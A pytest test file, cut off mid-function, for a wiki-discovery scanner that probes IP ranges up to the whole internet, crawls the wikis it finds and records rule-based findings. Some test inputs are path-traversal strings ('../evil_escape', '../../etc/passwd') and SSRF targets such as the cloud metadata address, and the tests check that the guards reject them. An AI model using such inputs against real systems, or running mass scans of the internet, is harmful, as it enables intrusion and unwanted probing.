def test_wiki_separated_review_and_results_exports(
    isolated_wiki_db,
    mock_wiki_network,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify Review and Results are cleanly separated by wiki, including per-wiki disk exports."""
    exports_dir = tmp_path / "per_wiki_exports"
    monkeypatch.setattr(settings, "exports_dir", exports_dir)

    app = create_app()
    client = TestClient(app)

    # 1. Verify wiki-separated UI elements & default wiki grouping option in index.html
    html = client.get("/?page=review").text
    for dom_id in (
        "reviewWikisCard",
        "reviewWikiSearchInput",
        "btnReviewAllWikis",
        "reviewWikisGrid",
        "reviewSelectedWikiBanner",
        "reviewListHeading",
        "resultsWikisStrip",
        "resultsByWikiContainer",
        "exportWikiScopeSelect",
        "btnSaveResultsPerWiki",
    ):
        assert f'id="{dom_id}"' in html
    assert '<option value="wiki" selected>' in html

    # 2. Seed two distinct wikis via Pass 1 + Pass 2
    r_scan = client.post(
        "/api/pass1/scan",
        json={
            "name": "Wiki-Separated Review & Results Scan",
            "ranges": ["127.0.0.1"],
            "ports": [mock_wiki_network["usemod_port"], mock_wiki_network["mediawiki_port"]],
            "allow_private_ips": True,
            "auto_pass2": True,
            "max_pages_per_wiki": 20,
            "sync": True,
        },
    )
    assert r_scan.status_code == 200
    assert r_scan.json()["wikis_confirmed"] == 2

    # 3. Review facets expose per-wiki metadata, severity breakdown, top rules, and curated_count
    r_all = client.get("/api/review/findings", params={"limit": 100})
    assert r_all.status_code == 200
    all_data = r_all.json()
    wiki_facets = all_data["facets"]["wikis"]
    assert len(wiki_facets) == 2
    for wf in wiki_facets:
        assert wf["findings_count"] > 0
        assert wf["curated_count"] == 0
        assert isinstance(wf["severity_counts"], dict)
        assert isinstance(wf["top_rules"], list) and len(wf["top_rules"]) >= 1
        assert "ai_verdict" in wf
        assert "ai_activity_score" in wf

    w1 = wiki_facets[0]
    w2 = wiki_facets[1]
    wid_1 = w1["id"]
    wid_2 = w2["id"]
    assert sum(wf["findings_count"] for wf in wiki_facets) == all_data["total_all"]

    # 4. Filtering Review by wiki_id scopes findings and rule/family/severity facets to that wiki
    r_w1 = client.get("/api/review/findings", params={"wiki_id": wid_1, "limit": 200})
    assert r_w1.status_code == 200
    w1_data = r_w1.json()
    assert w1_data["total_matching"] == w1["findings_count"]
    assert len(w1_data["findings"]) == w1["findings_count"]
    assert {f["wiki_target_id"] for f in w1_data["findings"]} == {wid_1}
    assert sum(w1_data["facets"]["severities"].values()) == w1["findings_count"]
    assert sum(r["count"] for r in w1_data["facets"]["rules"]) == w1["findings_count"]
    assert sum(f["count"] for f in w1_data["facets"]["families"]) == w1["findings_count"]
    assert len(w1_data["facets"]["wikis"]) == 2  # Still keeps wiki switcher complete

    r_w2 = client.get("/api/review/findings", params={"wiki_id": wid_2, "limit": 200})
    assert r_w2.status_code == 200
    w2_findings = r_w2.json()["findings"]
    assert len(w2_findings) >= 1

    # 5. Curate findings from both wikis and check updated curated_count per wiki
    w1_pick_ids = [f["id"] for f in w1_data["findings"][:2]]
    w2_pick_ids = [w2_findings[0]["id"]]
    assert (
        client.post(
            "/api/results/items",
            json={"finding_ids": w1_pick_ids, "reviewer_note": "Wiki 1 evidence", "priority_tag": "high"},
        ).status_code
        == 200
    )
    assert (
        client.post(
            "/api/results/items",
            json={"finding_ids": w2_pick_ids, "reviewer_note": "Wiki 2 evidence", "priority_tag": "medium"},
        ).status_code
        == 200
    )

    refreshed_facets = {wf["id"]: wf for wf in client.get("/api/review/findings").json()["facets"]["wikis"]}
    assert refreshed_facets[wid_1]["curated_count"] == len(w1_pick_ids)
    assert refreshed_facets[wid_2]["curated_count"] == len(w2_pick_ids)

    # 6. Results endpoint separates curated evidence into grouped wikis & filters by wiki_id
    r_res = client.get("/api/results")
    assert r_res.status_code == 200
    res_data = r_res.json()
    assert res_data["total"] == res_data["total_all"] == len(w1_pick_ids) + len(w2_pick_ids)
    assert len(res_data["wikis"]) == 2
    res_wikis_by_id = {g["wiki_target_id"]: g for g in res_data["wikis"]}
    assert res_wikis_by_id[wid_1]["curated_count"] == len(w1_pick_ids)
    assert res_wikis_by_id[wid_2]["curated_count"] == len(w2_pick_ids)
    assert len(res_wikis_by_id[wid_1]["findings"]) == len(w1_pick_ids)
    assert isinstance(res_wikis_by_id[wid_1]["rules"], list) and len(res_wikis_by_id[wid_1]["rules"]) >= 1

    r_res_w1 = client.get("/api/results", params={"wiki_id": wid_1})
    assert r_res_w1.status_code == 200
    res_w1_data = r_res_w1.json()
    assert res_w1_data["total"] == len(w1_pick_ids)
    assert res_w1_data["total_all"] == len(w1_pick_ids) + len(w2_pick_ids)
    assert {item["wiki_target_id"] for item in res_w1_data["results"]} == {wid_1}

    # 7. Single-wiki export scope & JSON group_by="wiki" output structure
    r_prev_grouped = client.post(
        "/api/results/preview",
        json={"format": "json", "group_by": "wiki", "fields": ["wiki_url", "rule_id", "severity", "reviewer_note"]},
    )
    assert r_prev_grouped.status_code == 200
    grouped_payload = json.loads(r_prev_grouped.json()["content"])
    assert grouped_payload["grouped_by"] == "wiki"
    assert len(grouped_payload["wiki_summaries"]) == 2
    assert len(grouped_payload["grouped_results"]) == 2

    r_save_w1 = client.post(
        "/api/results/save",
        json={"format": "json", "wiki_id": wid_1, "group_by": "none", "fields": ["wiki_url", "rule_id"]},
    )
    assert r_save_w1.status_code == 200
    save_w1_data = r_save_w1.json()
    assert save_w1_data["count"] == len(w1_pick_ids)
    assert Path(save_w1_data["full_path"]).exists()

    # 8. Save one file per wiki cleanly under exports_dir (+ path traversal check on directory_prefix)
    r_bad_prefix = client.post(
        "/api/results/save-per-wiki",
        json={"format": "md", "directory_prefix": "../evil_escape"},
    )
    assert r_bad_prefix.status_code == 400

    r_per_wiki = client.post(
        "/api/results/save-per-wiki",
        json={
            "format": "md",
            "fields": ["rule_id", "severity", "page_url", "reviewer_note"],
            "report_title": "Per-Wiki Triage",
            "analyst_name": "SOC Lead",
            "directory_prefix": "by_wiki_bundle",
        },
    )
    assert r_per_wiki.status_code == 200
    per_wiki_data = r_per_wiki.json()
    assert per_wiki_data["total_files"] == 2
    assert per_wiki_data["total_findings"] == len(w1_pick_ids) + len(w2_pick_ids)
    written_rel_paths = [f["relative_path"] for f in per_wiki_data["files"]]
    assert len(set(written_rel_paths)) == 2
    for fmeta in per_wiki_data["files"]:
        assert fmeta["relative_path"].startswith("by_wiki_bundle/")
        saved_p = Path(fmeta["full_path"])
        assert saved_p.exists()
        assert w1["candidate_url"] in saved_p.read_text(encoding="utf-8") or w2["candidate_url"] in saved_p.read_text(encoding="utf-8")

    # 9. Remove only wid_1 curated findings from Results; wid_2 remains intact
    r_rm_w1 = client.post("/api/results/remove", json={"wiki_id": wid_1})
    assert r_rm_w1.status_code == 200
    assert r_rm_w1.json()["curated_count"] == len(w2_pick_ids)
    after_rm = client.get("/api/results").json()
    assert after_rm["total"] == len(w2_pick_ids)
    assert [g["wiki_target_id"] for g in after_rm["wikis"]] == [wid_2]


def test_file_based_presets_no_hardcoding_zone_loading_and_scan(
    isolated_wiki_db,
    mock_wiki_network,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify file-based presets from presets/, removal of hardcoded presets, API/UI/CLI selection, and scanning."""
    project_root = Path(__file__).resolve().parent.parent
    presets_module_src = (
        project_root / "src" / "sentinal_wiki_spider" / "spider" / "presets.py"
    ).read_text(encoding="utf-8")
    assert "BUILTIN_AGENT_WIKI_URLS" not in presets_module_src
    assert "wikiservice.at" not in presets_module_src
    assert "178.105.23.0/24" not in presets_module_src

    index_html_src = (
        project_root / "src" / "sentinal_wiki_spider" / "ui" / "templates" / "index.html"
    ).read_text(encoding="utf-8")
    assert 'data-range="preset:' not in index_html_src

    # 1. Migrated preset files + existing presets/ directory files load accurately
    migrated = {
        p.preset_id: p
        for p in get_wiki_presets(include_ranges=True, group="root")
    }
    assert {
        "preset:prowiki-wikiservice",
        "preset:oddmuse-wikis",
        "preset:mediawiki-sandboxes",
        "preset:collision-agg-subnet",
        "preset:all-known-agent-wikis",
        "preset:custom_sites",
    } <= set(migrated.keys())
    assert migrated["preset:collision-agg-subnet"].ports == [8090, 80, 443]
    assert migrated["preset:collision-agg-subnet"].ranges == ["178.105.23.0/24"]
    assert migrated["preset:collision-agg-subnet"].category == "subnet"
    assert len(migrated["preset:prowiki-wikiservice"].ranges) == 7
    assert len(migrated["preset:all-known-agent-wikis"].ranges) == 14
    assert migrated["preset:custom_sites"].ranges == ["45.112.84.0/22", "103.51.164.0/22"]

    # .zone dotfile deduplication and MD5SUM exclusion
    all_meta = get_wiki_presets(include_ranges=False)
    all_ids = {p.preset_id for p in all_meta}
    assert "preset:ipv6/MD5SUM" not in all_ids
    assert not any("md5sum" in pid.lower() for pid in all_ids)
    v4_dotzone = get_wiki_preset("preset:ipv4/.zone", include_ranges=True)
    assert v4_dotzone is not None
    assert v4_dotzone.target_count == 7
    assert len(v4_dotzone.ranges) == 7

    # Alias resolution & large zone fast truncation
    r_alias, _ = resolve_preset_targets("preset:ipv4/de.zone")
    assert len(r_alias) == 11089
    r_path_alias, _ = resolve_preset_targets("presets/custom_sites.txt")
    assert r_path_alias == ["45.112.84.0/22", "103.51.164.0/22"]

    us_exp = expand_target_specifications(["preset:ipv4/us"], ports=[80], max_hosts=10)
    assert us_exp.unique_hosts_count == 10
    assert us_exp.truncated is True
    assert us_exp.normalized_ranges == ["preset:ipv4/us"]

    # 2. API filtering, detail endpoint & UI DOM elements
    app = create_app()
    client = TestClient(app)

    r_ui = client.get("/")
    assert r_ui.status_code == 200
    for dom_id in (
        "wikiPresetPills",
        "presetGroupSelect",
        "presetSearchInput",
        "presetFileSelect",
        "btnAddSelectedPreset",
        "btnReloadPresets",
        "btnClearScanRanges",
        "presetSelectedMeta",
        "cfgPass1MaxHosts",
    ):
        assert f'id="{dom_id}"' in r_ui.text

    r_all = client.get("/api/presets")
    assert r_all.status_code == 200
    all_data = r_all.json()
    assert all_data["total"] >= 480
    assert {g["value"] for g in all_data["groups"]} >= {"__root__", "ipv4", "ipv6"}
    sample_item = next(p for p in all_data["presets"] if p["preset_id"] == "preset:custom_sites")
    assert sample_item["ranges"] == []
    assert sample_item["sample_ranges"] == ["45.112.84.0/22", "103.51.164.0/22"]
    assert sample_item["target_count"] == 2

    r_v4_de = client.get("/api/presets", params={"group": "ipv4", "q": "de.zone"})
    assert r_v4_de.status_code == 200
    assert any(p["preset_id"] == "preset:ipv4/de" for p in r_v4_de.json()["presets"])

    r_inc = client.get("/api/presets", params={"group": "root", "q": "custom_sites", "include_ranges": "true"})
    assert r_inc.status_code == 200
    assert r_inc.json()["presets"][0]["ranges"] == ["45.112.84.0/22", "103.51.164.0/22"]

    r_detail = client.get("/api/presets/detail", params={"preset_id": "preset:custom_sites"})
    assert r_detail.status_code == 200
    assert r_detail.json()["ranges"] == ["45.112.84.0/22", "103.51.164.0/22"]
    assert client.get("/api/presets/detail", params={"preset_id": "preset:does-not-exist"}).status_code == 404

    # 3. Empty presets_dir proves zero hardcoded presets remain
    empty_presets_dir = tmp_path / "empty_presets"
    empty_presets_dir.mkdir()
    monkeypatch.setattr(settings, "presets_dir", empty_presets_dir)
    assert get_wiki_presets() == []
    assert resolve_preset_targets("preset:prowiki-wikiservice") == ([], [])
    assert client.get("/api/presets").json()["presets"] == []

    # 4. Custom temporary presets (.txt, .json, nested, collision, traversal) + live scan
    custom_dir = tmp_path / "custom_presets"
    custom_dir.mkdir()
    (custom_dir / "lab_wiki.txt").write_text(
        "# label: Local Mock Wiki\n"
        "# description: Local UseMod test instance\n"
        f"# ports: {mock_wiki_network['usemod_port']}\n"
        "# category: lab\n"
        "127.0.0.1 # inline comment ignored\n"
        "127.0.0.1\n",
        encoding="utf-8",
    )
    (custom_dir / "nested").mkdir()
    (custom_dir / "nested" / "json_list.json").write_text(
        json.dumps(
            {
                "label": "JSON Targets",
                "ports": [80, 443],
                "ranges": ["93.184.216.34", "93.184.216.34"],
            }
        ),
        encoding="utf-8",
    )
    (custom_dir / "dup.txt").write_text("93.184.216.10\n", encoding="utf-8")
    (custom_dir / "dup.zone").write_text("93.184.216.11\n", encoding="utf-8")
    monkeypatch.setattr(settings, "presets_dir", custom_dir)

    custom_presets = get_wiki_presets()
    custom_ids = {p.preset_id for p in custom_presets}
    assert custom_ids == {
        "preset:lab_wiki",
        "preset:nested/json_list",
        "preset:dup.txt",
        "preset:dup.zone",
    }
    assert resolve_preset_targets("preset:../../etc/passwd") == ([], [])
    assert resolve_preset_targets("preset:nested/json_list") == (["93.184.216.34"], [80, 443])

    # Run Pass 1 + Pass 2 via API using the custom file preset
    r_scan = client.post(
        "/api/pass1/scan",
        json={
            "name": "Preset Scan Test",
            "ranges": ["preset:lab_wiki"],
            "allow_private_ips": True,
            "auto_pass2": True,
            "max_pages_per_wiki": 10,
            "sync": True,
        },
    )
    assert r_scan.status_code == 200
    scan_res = r_scan.json()
    assert scan_res["wikis_confirmed"] == 1

    # CLI `presets` command reflects active presets_dir
    runner = CliRunner()
    res_cli_presets = runner.invoke(cli_app, ["presets", "--search", "lab_wiki"])
    assert res_cli_presets.exit_code == 0
    assert "preset:lab_wiki" in res_cli_presets.output
    assert "Local Mock Wiki" in res_cli_presets.output


def test_wildcard_presets_and_streaming(tmp_path: Path, monkeypatch) -> None:
    """Verify preset:all, preset:*, folder wildcards, and token streaming."""
    presets_dir = tmp_path / "wild_presets"
    presets_dir.mkdir()
    (presets_dir / "root_one.txt").write_text("# ports: 8080\n93.184.216.10\n", encoding="utf-8")
    (presets_dir / "ipv4").mkdir()
    (presets_dir / "ipv4" / "aa.zone").write_text("1.0.0.0/29\n93.184.216.10\n", encoding="utf-8")
    (presets_dir / "ipv6").mkdir()
    (presets_dir / "ipv6" / "bb.zone").write_text("# ports: 443\n2001:db8:1::/126\n", encoding="utf-8")
    monkeypatch.setattr(settings, "presets_dir", presets_dir)

    assert is_wildcard_preset_spec("preset:all")
    assert is_wildcard_preset_spec("preset:*")
    assert is_wildcard_preset_spec("preset:ipv4/*")
    assert not is_wildcard_preset_spec("preset:root_one")

    all_matched = resolve_matching_presets("preset:all")
    assert {p.preset_id for p in all_matched} == {
        "preset:root_one",
        "preset:ipv4/aa",
        "preset:ipv6/bb",
    }
    assert {p.preset_id for p in resolve_matching_presets("preset:ipv4/*")} == {"preset:ipv4/aa"}
    assert {p.preset_id for p in resolve_matching_presets("preset:root/*")} == {"preset:root_one"}

    streamed = list(iter_preset_target_tokens("preset:all"))
    assert "93.184.216.10" in streamed
    assert "1.0.0.0/29" in streamed
    assert "2001:db8:1::/126" in streamed

    tokens, ports = resolve_preset_targets("preset:all")
    assert tokens == ["93.184.216.10", "1.0.0.0/29", "2001:db8:1::/126"]
    assert set(ports) == {8080, 443}


def test_whole_internet_streaming_bogon_exclusion_and_feistel() -> None:
    """Verify O(1) whole-internet planning, Feistel bijection, bogon subtraction, and Phase 1 priority."""
    for size in (2, 17, 256, 1000, 4096):
        seen = {_feistel_perm(i, size) for i in range(size)}
        assert len(seen) == size
        assert seen == set(range(size))

    # Strict disallowed CIDR must still reject
    strict_res = expand_target_specifications(["192.168.1.0/30"], ports=[80], allow_private_ips=False)
    assert strict_res.endpoints == []
    assert len(strict_res.rejected_targets) == 1

    # Whole internet plan with unlimited hosts (max_hosts=0) excludes private/reserved subnets
    plan = plan_target_specifications(
        ["https://wiki.example.org/wiki", "0.0.0.0/0", "::/0"],
        ports=[80],
        max_hosts=0,
        allow_private_ips=False,
    )
    assert plan.host_cap is None
    assert plan.rejected_targets == []
    assert plan.planned_hosts_estimate > 3_700_000_000
    assert plan.planned_endpoints_count == plan.planned_hosts_estimate

    first_50 = []
    for idx, ep in enumerate(iter_target_endpoints(plan)):
        first_50.append(ep)
        if idx >= 49:
            break
    assert len(first_50) == 50
    assert first_50[0].candidate_url == "https://wiki.example.org/wiki"
    for ep in first_50[1:]:
        assert not ep.ip_address.startswith(("127.", "10.", "192.168."))


def test_host_rate_limiter_lru_eviction() -> None:
    """Verify HostRateLimiter bounds memory across many distinct hosts (evicting down below max)."""
    limiter = HostRateLimiter(min_interval_sec=0.0, cooldown_sec=0.01, max_tracked_hosts=64)

    async def _run() -> None:
        for i in range(90):
            url = f"http://203.0.113.{(i % 200) + 1}:8{i:03d}/wiki" if i < 20 else f"http://host-{i}.example.org/wiki"
            async with limiter.slot(url):
                pass
            if i % 5 == 0:
                limiter.cooldown(url, delay_sec=0.0)

    asyncio.run(_run())
    assert len(limiter._states) <= 64


def test_pass1_ssrf_redirect_guard_and_store_non_wikis_false(
    isolated_wiki_db,
    mock_wiki_network,
) -> None:
    """Verify Pass 1 redirect SSRF guard and store_non_wikis=False persistence filtering."""

    async def _check_redirects() -> None:
        assert await _is_safe_redirect_url(
            "https://example.org/wiki",
            allow_private_ips=False,
            connect_timeout_sec=1.0,
        ) is True
        assert await _is_safe_redirect_url(
            "http://127.0.0.1/admin",
            allow_private_ips=False,
            connect_timeout_sec=1.0,
        ) is False
        assert await _is_safe_redirect_url(
            "http://localhost:8080/wiki",
            allow_private_ips=False,
            connect_timeout_sec=1.0,
        ) is False
        assert await _is_safe_redirect_url(
            "http://169.254.169.254/latest",
            allow_private_ips=False,
            connect_timeout_sec=1.0,
        ) is False
        assert await _is_safe_redirect_url(
            "ftp://example.org/file",
            allow_private_ips=False,
            connect_timeout_sec=1.0,
        ) is False
        assert await _is_safe_redirect_url(
            "http://127.0.0.1/wiki",
            allow_private_ips=True,
            connect_timeout_sec=1.0,
        ) is True

    asyncio.run(_check_redirects())

    with get_session() as session:
        job = execute_pass1_scan(
            session,
            Pass1JobConfig(
                name="Wikis Only Filter Test",
                ranges=[
                    f"127.0.0.1:{mock_wiki_network['usemod_port']}",
                    f"127.0.0.1:{mock_wiki_network['nginx_port']}",
                ],
                ports=[mock_wiki_network["usemod_port"], mock_wiki_network["nginx_port"]],
                allow_private_ips=True,
                store_non_wikis=False,
            ),
        )
        assert job["live_hosts_found"] == 2
        assert job["wikis_confirmed"] == 1

        repo = WikiSpiderRepository(session)
        all_rows = repo.list_wiki_targets(only_wikis=False)
        assert len(all_rows) == 1
        assert all_rows[0].is_wiki is True


def test_selective_pass2_grouping_search_api_and_ui_controls(
    isolated_wiki_db,
    mock_wiki_network,
) -> None:
    """Verify GET /api/wikis?q=..., selective Pass 2 execution on chosen IDs, and UI DOM controls."""
    client = TestClient(create_app())

    r_p1 = client.post(
        "/api/pass1/scan",
        json={
            "name": "Multi-Wiki Pass 1",
            "ranges": [
                f"127.0.0.1:{mock_wiki_network['usemod_port']}",
                f"127.0.0.1:{mock_wiki_network['mediawiki_port']}",
                f"127.0.0.1:{mock_wiki_network['dokuwiki_port']}",
            ],
            "allow_private_ips": True,
            "auto_pass2": False,
            "sync": True,
        },
    )
    assert r_p1.status_code == 200
    assert r_p1.json()["wikis_confirmed"] == 3

    r_all = client.get("/api/wikis", params={"only_wikis": "true"})
    assert r_all.status_code == 200
    wikis = r_all.json()["wikis"]
    assert len(wikis) == 3

    # Search filter by title / engine
    r_q = client.get("/api/wikis", params={"only_wikis": "true", "q": "Internal Docs"})
    assert r_q.status_code == 200
    assert len(r_q.json()["wikis"]) == 1
    assert r_q.json()["wikis"][0]["wiki_engine"] == "dokuwiki"

    by_engine = {w["wiki_engine"]: w for w in wikis}
    selected_ids = [by_engine["usemod_prowiki"]["id"], by_engine["dokuwiki"]["id"]]
    skipped_id = by_engine["mediawiki"]["id"]

    # Launch Pass 2 selectively on only 2 of the 3 discovered wikis
    r_p2 = client.post(
        "/api/pass2/crawl",
        json={
            "name": "Selective Pass 2",
            "wiki_target_ids": selected_ids,
            "max_pages_per_wiki": 10,
            "max_depth": 2,
            "sync": True,
        },
    )
    assert r_p2.status_code == 200
    p2_res = r_p2.json()
    assert {w["id"] for w in p2_res["wikis"]} == set(selected_ids)

    r_after = client.get("/api/wikis", params={"only_wikis": "true"}).json()["wikis"]
    after_by_id = {w["id"]: w for w in r_after}
    assert after_by_id[selected_ids[0]]["pass2_status"] == "completed"
    assert after_by_id[selected_ids[1]]["pass2_status"] == "completed"
    assert after_by_id[skipped_id]["pass2_status"] == "not_started"
    assert after_by_id[skipped_id]["ai_verdict"] == "unverified"

    # Verify UI HTML includes all-preset, whole-internet, selection & grouping controls
    html = client.get("/").text
    for expected_id in (
        "btnAddAllPresets",
        "btnAddWholeInternet",
        "btnAddGroupPresets",
        "chkUnlimitedHosts",
        "chkStoreNonWikis",
        "btnCrawlSelected",
        "btnSelectUnverifiedWikis",
        "btnSelectAllVisibleWikis",
        "btnClearSelectedWikis",
        "chkSelectAllWikisHeader",
        "groupWikisBy",
        "filterWikiSearch",
    ):
        assert f'id="{expected_id}"' in html
    for grp_val in ('value="engine"', 'value="fingerprint"', 'value="endpoint"', 'value="title"'):
        assert grp_val in html


def test_indexed_endpoint_seek_parity_and_subpath_tracking(isolated_wiki_db) -> None:
    """Verify O(1) indexed endpoint seek parity and Pass 1 processed IP:port/URL tracking."""
    from sentinal_wiki_spider.db.repositories import Pass1ProcessedTracker
    from sentinal_wiki_spider.spider.ranges import (
        SpiderEndpoint,
        iter_indexed_target_endpoints,
        plan_target_specifications,
    )

    init_db()

    # 1. Mixed direct URLs + hostname + public IPv4 CIDR + global IPv6 range seek parity
    mixed_plan = plan_target_specifications(
        [
            "https://wikiservice.at/dse/wiki.cgi",
            "https://wikiservice.at/probier/wiki.cgi",
            "wiki.example.org",
            "8.8.8.0/30",
            "2606:4700:4700::/126",
        ],
        ports=[80, 443],
        allow_private_ips=False,
        max_hosts=500,
    )
    full_mixed = list(iter_indexed_target_endpoints(mixed_plan, start_index=0))
    assert len(full_mixed) > 8
    assert [idx for idx, _ in full_mixed] == list(range(len(full_mixed)))
    for offset in (0, 1, 2, 3, len(full_mixed) // 2, len(full_mixed) - 1, len(full_mixed), len(full_mixed) + 5):
        sliced = list(iter_indexed_target_endpoints(mixed_plan, start_index=offset))
        assert sliced == full_mixed[offset:]

    # 2. Pure large IPv4 Feistel pool O(1) seek parity
    v4_plan = plan_target_specifications(
        ["8.8.0.0/16"],
        ports=[80, 443],
        allow_private_ips=False,
        max_hosts=5000,
    )
    assert not v4_plan.direct_items and not v4_plan.v6_pools
    full_v4_head = list(iter_indexed_target_endpoints(v4_plan, start_index=0))
    seek_idx = 3000
    sought_v4 = list(iter_indexed_target_endpoints(v4_plan, start_index=seek_idx))
    assert sought_v4 == full_v4_head[seek_idx:]

    # 3. Pass1ProcessedTracker: IPv4 u16 + bitset_zlib threshold (>= 2048 hosts) + URL subpath distinction
    with get_session() as session:
        repo = WikiSpiderRepository(session)
        seed_job = repo.create_pass1_job(
            name="Tracker Unit Seed",
            target_ranges=["198.51.0.0/16"],
            ports=[80],
            config={},
            total_endpoints_planned=2101,
            auto_pass2=False,
        )
        session.flush()
        tracker = Pass1ProcessedTracker(session)
        # 2100 IPs in one /16:80 triggers upgrade from packed u16 to bitset_zlib on flush
        for host_suffix in range(2100):
            octet_c = host_suffix // 256
            octet_d = host_suffix % 256
            tracker.record_completed(
                SpiderEndpoint(
                    ip_address=f"198.51.{octet_c}.{octet_d}",
                    port=80,
                    scheme="http",
                ),
                was_alive=False,
                is_wiki=False,
                job_id=seed_job.id,
            )
        # Same host+port, distinct subpath seed URLs stay isolated
        dse_ep = SpiderEndpoint(
            ip_address="0.0.0.0",
            port=443,
            scheme="https",
            hostname="wikiservice.at",
            seed_url="https://wikiservice.at/dse/wiki.cgi",
        )
        probier_ep = SpiderEndpoint(
            ip_address="0.0.0.0",
            port=443,
            scheme="https",
            hostname="wikiservice.at",
            seed_url="https://wikiservice.at/probier/wiki.cgi",
        )
        tracker.record_completed(dse_ep, was_alive=True, is_wiki=True, job_id=seed_job.id)
        tracker.flush()
        session.commit()

    with get_session() as session:
        repo = WikiSpiderRepository(session)
        summary = repo.get_processed_endpoints_summary()
        assert summary["ipv4_endpoints"] == 2100
        assert summary["ipv4_blocks"] == 1
        assert summary["other_endpoints"] == 1
        assert summary["total_processed"] == 2101
        assert summary["ports"] == [80, 443]

        reloaded = Pass1ProcessedTracker(session)
        assert reloaded.is_processed(SpiderEndpoint(ip_address="198.51.0.10", port=80, scheme="http")) is True
        assert reloaded.is_processed(SpiderEndpoint(ip_address="198.51.8.51", port=80, scheme="http")) is True
        # Same IP on another port or unprobed IP in same /16 must remain unprocessed
        assert reloaded.is_processed(SpiderEndpoint(ip_address="198.51.0.10", port=443, scheme="https")) is False
        assert reloaded.is_processed(SpiderEndpoint(ip_address="198.51.20.1", port=80, scheme="http")) is False
        # Subpath specificity check
        assert reloaded.is_processed(dse_ep) is True
        assert reloaded.is_processed(probier_ep) is False


def test_pass1_checkpoint_stop_resume_skips_dead_and_alive_and_promotes_pass2(
    isolated_wiki_db: Path,
    mock_wiki_network: dict,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Verify Pass 1 tracks processed dead+alive IP:ports, resumes after stop, skips processed on rerun, and chains Pass 2."""
    import sentinal_wiki_spider.spider.pass1_scanner as p1_scan
    from sentinal_wiki_spider.db.models import Pass1Job
    from sentinal_wiki_spider.spider.pass1_scanner import Pass1JobConfig, execute_pass1_scan

    init_db()
    usemod_port = int(mock_wiki_network["usemod_port"])
    mw_port = int(mock_wiki_network["mediawiki_port"])
    # Pick deterministic unused loopback ports for dead endpoint simulation
    dead_port_1 = usemod_port + 40
    dead_port_2 = usemod_port + 41
    dead_port_3 = usemod_port + 42

    probe_log: list[tuple[str, int]] = []
    orig_probe = p1_scan._probe_single_endpoint
    stop_after_two = True
    in_flight_cancelled = threading.Event()
    allow_inflight_continue = threading.Event()

    async def _controlled_probe(ep, client, config, **kwargs):
        nonlocal stop_after_two
        probe_log.append((ep.ip_address, ep.port))
        # Delay the 3rd endpoint cleanly so we catch it in-flight when stop fires
        if stop_after_two and len(probe_log) >= 3:
            in_flight_cancelled.set()
            try:
                await asyncio.sleep(5.0)
            except asyncio.CancelledError:
                raise
        return await orig_probe(ep, client, config, **kwargs)

    monkeypatch.setattr(p1_scan, "_probe_single_endpoint", _controlled_probe)

    targets = [
        f"127.0.0.1:{usemod_port}",
        f"127.0.0.1:{dead_port_1}",
        f"127.0.0.1:{dead_port_2}",
        f"127.0.0.1:{mw_port}",
    ]

    app = create_app()
    with TestClient(app) as client:
        # 1. Start async Pass 1 job (1 worker so order [0, 1, 2, 3] is deterministic)
        r_start = client.post(
            "/api/pass1/scan",
            json={
                "name": "Stoppable Checkpoint Scan",
                "ranges": targets,
                "concurrency": 1,
                "pass1_workers": 1,
                "crawl_concurrency": 2,
                "pass2_workers": 2,
                "connect_timeout_sec": 0.4,
                "read_timeout_sec": 1.0,
                "allow_private_ips": True,
                "auto_pass2": True,
                "skip_processed": True,
                "sync": False,
            },
        )
        assert r_start.status_code == 200
        job_id = int(r_start.json()["pass1_job_id"])
        assert r_start.json()["concurrency"] == 1
        assert r_start.json()["pass2_concurrency"] == 2

        assert in_flight_cancelled.wait(timeout=8.0)
        # Wait briefly so endpoints 0 and 1 flush before stopping #2 in-flight
        deadline = time.time() + 5.0
        while time.time() < deadline:
            with get_session() as s:
                j_row = s.get(Pass1Job, job_id)
                if j_row and int(j_row.resume_cursor or 0) >= 2:
                    break
            time.sleep(0.05)

        r_stop = client.post(f"/api/pass1/jobs/{job_id}/stop")
        assert r_stop.status_code == 200

        # Wait until worker winds down completely
        deadline = time.time() + 6.0
        while time.time() < deadline:
            with get_session() as s:
                if not p1_scan.is_pass1_job_active(s, job_id):
                    j_stopped = s.get(Pass1Job, job_id)
                    if j_stopped and j_stopped.status == "stopped":
                        break
            time.sleep(0.05)

        stop_after_two = False
        allow_inflight_continue.set()
        probed_before_resume = list(probe_log)
        assert len(probed_before_resume) >= 3  # 0 (alive), 1 (dead), 2 (cancelled in-flight)

        # Verify dead + alive completed before stop were recorded, cancelled #2 was NOT recorded
        r_proc = client.get("/api/pass1/processed")
        assert r_proc.status_code == 200
        proc_before = r_proc.json()
        assert proc_before["total_processed"] == 2
        assert usemod_port in proc_before["ports"]
        assert dead_port_1 in proc_before["ports"]
        assert dead_port_2 not in proc_before["ports"]

        with get_session() as s:
            j_chk = WikiSpiderRepository(s).get_pass1_job(job_id)
            assert j_chk is not None
            assert j_chk.status == "stopped"
            assert j_chk.endpoints_probed == 2
            assert j_chk.resume_cursor == 2
            assert j_chk.last_checkpoint_at is not None

        # 2. Resume the stopped job via API with overridden worker counts!
        probe_log.clear()
        r_resume = client.post(
            f"/api/pass1/jobs/{job_id}/resume",
            json={"pass1_workers": 3, "pass2_workers": 4, "skip_processed": True},
        )
        assert r_resume.status_code == 200
        assert r_resume.json()["resumed"] is True
        assert r_resume.json()["concurrency"] == 3
        assert r_resume.json()["pass2_concurrency"] == 4

        deadline = time.time() + 15.0
        final_job = None
        while time.time() < deadline:
            jobs = client.get("/api/pass1/jobs").json()["jobs"]
            match = next((j for j in jobs if j["id"] == job_id), None)
            if match and match["status"] in ("completed", "failed"):
                # Also wait for promoted Pass 2 job if created
                if match.get("promoted_pass2_job_id"):
                    p2_jobs = client.get("/api/pass2/jobs").json()["jobs"]
                    p2 = next((x for x in p2_jobs if x["id"] == match["promoted_pass2_job_id"]), None)
                    if p2 and p2["status"] in ("completed", "failed"):
                        final_job = match
                        break
                elif match["status"] == "completed":
                    # Wait briefly for auto_pass2 to register promoted_pass2_job_id
                    time.sleep(0.05)
                    jobs2 = client.get("/api/pass1/jobs").json()["jobs"]
                    final_job = next((j for j in jobs2 if j["id"] == job_id), match)
                    if final_job.get("promoted_pass2_job_id"):
                        p2_jobs = client.get("/api/pass2/jobs").json()["jobs"]
                        p2 = next((x for x in p2_jobs if x["id"] == final_job["promoted_pass2_job_id"]), None)
